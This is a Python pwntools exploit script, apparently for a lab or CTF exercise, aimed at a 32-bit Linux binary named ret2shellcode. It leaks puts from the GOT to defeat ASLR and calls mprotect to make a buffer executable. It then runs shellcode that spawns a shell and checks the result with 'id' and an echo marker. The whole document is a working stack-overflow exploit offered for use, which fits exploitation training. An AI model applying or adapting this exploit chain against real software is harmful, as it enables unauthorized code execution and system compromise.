#!/usr/bin/env python3
# -*- coding: utf-8 -*-
from __future__ import annotations

import sys

from pwn import ELF, asm, context, log, p32, process, shellcraft, u32

context(arch="i386", os="linux", log_level="info")

BIN = "/root/lab2/targets/ex2a/ret2shellcode"
LIBC = "/lib/i386-linux-gnu/libc.so.6"
OFFSET1 = 112  # 第一次进 main（gdb 实测）
OFFSET2_CANDIDATES = (104, 112, 96, 120)  # 第二次进 main，实测 104，其余为兜底

elf = ELF(BIN, checksec=False)
libc = ELF(LIBC, checksec=False)

puts_plt = elf.plt["puts"]
puts_got = elf.got["puts"]
main = elf.symbols["main"]
buf2 = elf.symbols["buf2"]
puts_off = libc.symbols["puts"]
mprotect_off = libc.symbols["mprotect"]

PAGE = buf2 & ~0xFFF

print(f"[*] puts@plt   = {puts_plt:#x}")
print(f"[*] puts@got   = {puts_got:#x}")
print(f"[*] main       = {main:#x}")
print(f"[*] buf2       = {buf2:#x}  (page {PAGE:#x})")
print(f"[*] puts 偏移   = {puts_off:#x}")
print(f"[*] mprotect   = {mprotect_off:#x}")


def build_stage2(libc_base: int, off2: int, sh: bytes) -> bytes:
    chain = b"".join(
        [
            p32(libc_base + mprotect_off),
            p32(buf2),  # mprotect 的返回地址 -> 直接进 shellcode
            p32(PAGE),  # arg1 起始地址（须页对齐）
            p32(0x1000),  # arg2 长度
            p32(0x7),  # arg3 PROT_READ|PROT_WRITE|PROT_EXEC
        ]
    )
    return sh.ljust(off2, b"B") + chain


def attempt(off2: int, sh: bytes) -> bool:
    p = process(BIN)
    p.recvuntil(b"!!!\n")

    payload1 = b"A" * OFFSET1 + p32(puts_plt) + p32(main) + p32(puts_got)
    p.sendline(payload1)

    p.recvuntil(b"bye bye ~")
    leak = u32(p.recvn(4))
    libc_base = leak - puts_off
    log.info(f"泄漏 puts() = {leak:#x}")
    log.info(f"libc base  = {libc_base:#x}")

    if libc_base & 0xFFF:
        log.warning("libc base 未按页对齐，泄漏失败")
        p.close()
        return False

    p.recvuntil(b"!!!\n")  # main 重新运行
    p.sendline(build_stage2(libc_base, off2, sh))
    p.sendline(b"echo R2S_PWNED_$((6*7))")
    p.sendline(b"id")
    p.sendline(b"exit")
    out = p.recvall(timeout=5)
    p.close()
    ok = b"R2S_PWNED_42" in out
    if ok:
        print(out.decode("utf-8", "replace"))
    return ok


def main_flow() -> int:
    sh = asm(shellcraft.i386.linux.sh())
    print(f"[*] shellcode  {len(sh)} 字节")

    for off2 in OFFSET2_CANDIDATES:
        print(f"\n[+] 尝试阶段2偏移 offset2={off2}")
        if attempt(off2, sh):
            print("\n==== 结论 ====")
            print("shellcode 执行并拿到 shell : True")
            print(f"阶段2 实际偏移 = {off2}")
            print("RESULT: PASS")
            return 0

    print("\n==== 结论 ====")
    print("所有候选偏移均失败")
    print("RESULT: FAIL")
    return 1


if __name__ == "__main__":
    sys.exit(main_flow())
